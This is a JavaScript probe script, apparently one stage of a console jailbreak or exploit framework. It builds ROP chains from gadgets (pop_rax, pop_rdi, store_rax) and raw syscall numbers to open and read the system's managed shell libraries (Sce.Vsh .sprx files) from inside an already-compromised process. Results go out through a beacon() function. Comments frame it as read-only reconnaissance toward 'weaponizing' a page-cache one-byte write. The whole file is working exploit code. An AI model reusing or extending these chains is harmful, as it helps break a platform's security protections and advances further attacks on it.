// probe526 — read-only page-cache recon of the managed shell DLLs.
//
// Page-cache weaponization report §4.4/§5.4: the managed `Sce.Vsh.*.sprx`
// files are the best conditional target for the confirmed page-cache 1-byte
// write.  The first question is whether their SELF payload is plaintext IL
// (`MZ`/`BSJB`/`PE\0\0`) rather than high-entropy ciphertext.
//
// This probe is READ-ONLY.  It builds `<app>/common_ex/lib/<name>` for the
// three known managed libraries and reads three offsets from each.  The app
// name is randomized per boot, so it comes from randomized_path (602), exactly
// as probe173 did.  No page-cache edit, no write, no slide.
const P526_BUF = 0x200;
const NAMES = [
  'Sce.Vsh.dll.sprx',
  'Sce.Vsh.Registry.dll.sprx',
  'Sce.Vsh.AppDbWrapper.dll.sprx',
];
const PREFIX = '/common_ex/lib/';
const OFFS = [0, 0x1000, 0x10000];
function qwords(str) {
  const bytes = [];
  for (let i = 0; i < str.length; i++) bytes.push(str.charCodeAt(i) & 0xff);
  const out = [];
  for (let i = 0; i < bytes.length; i += 8) {
    let v = 0n;
    for (let j = 0; j < 8; j++) {
      const b = i + j < bytes.length ? bytes[i + j] : 0;
      v |= BigInt(b) << BigInt(8 * j);
    }
    out.push(v);
  }
  return out;
}
function poc_prepare() {
  const bufs = [];
  for (let i = 0; i < NAMES.length * OFFS.length; i++) bufs.push(malloc(P526_BUF));
  globalThis.P526 = { pbuf: malloc(0x200), lenp: malloc(8), bufs };
  for (let i = 0; i < 0x200; i++) write8(P526.pbuf + i, 0);
  write64(P526.lenp, 0x100);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const { pbuf, lenp, bufs } = globalThis.P526;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const ROUND = globalThis.POC_ROUND;
  const store = (addr, value) => ({
    raw: [t.pop_rax, value, t.pop_rdi, addr, t.store_rax],
  });
  if (ROUND === 0) {
    const calls = [];
    const rp = Number(t.errno_fn) - OFFSETS.lk_errno + 0x1c200; // randomized_path 602 stub
    calls.push({ address: rp, args: [0, pbuf, lenp], tag: 'rpath' });
    for (let n = 0; n < NAMES.length; n++) {
      const qs = qwords(PREFIX + NAMES[n] + '\0');
      for (let i = 0; i < qs.length; i++) calls.push(store(pbuf + 10 + i * 8, qs[i]));
      calls.push({ rax: 5, address: t.syscall_wrapper, args: [pbuf, 0, 0], tag: 'open' + n }); // open O_RDONLY
    }
    calls.push(ER);
    return calls;
  }
  if (ROUND === 1) {
    const calls = [];
    for (let n = 0; n < NAMES.length; n++) {
      const fd = 5 + n; // probe170/173: first free fd is 5
      for (let oi = 0; oi < OFFS.length; oi++) {
        const off = OFFS[oi];
        const buf = bufs[n * OFFS.length + oi];
        calls.push({ rax: 0x1de, address: t.syscall_wrapper, args: [fd, off, 0], tag: `seek${n}_${off.toString(16)}` }); // lseek SEEK_SET
        calls.push({ rax: 3, address: t.syscall_wrapper, args: [fd, buf, P526_BUF], tag: `read${n}_${off.toString(16)}` }); // read
      }
    }
    calls.push(ER);
    const out = [];
    for (let i = 0; i < bufs.length; i++) out.push({ tag: 'b' + i, addr: bufs[i], length: 0x100 });
    globalThis.PROBE_OUTPUTS = out;
    return calls;
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) {
    beacon('P526R', `open0=${num(v[1])}|open1=${num(v[2])}|open2=${num(v[3])}`);
    return false;
  }
  if (R === 1) {
    beacon('P526D', `r0=${num(v[1])}|r1=${num(v[2])}|r2=${num(v[3])}`);
    return false;
  }
  beacon('P526', 'managed-IL recon done');
  return false;
}
function poc_finish() {}
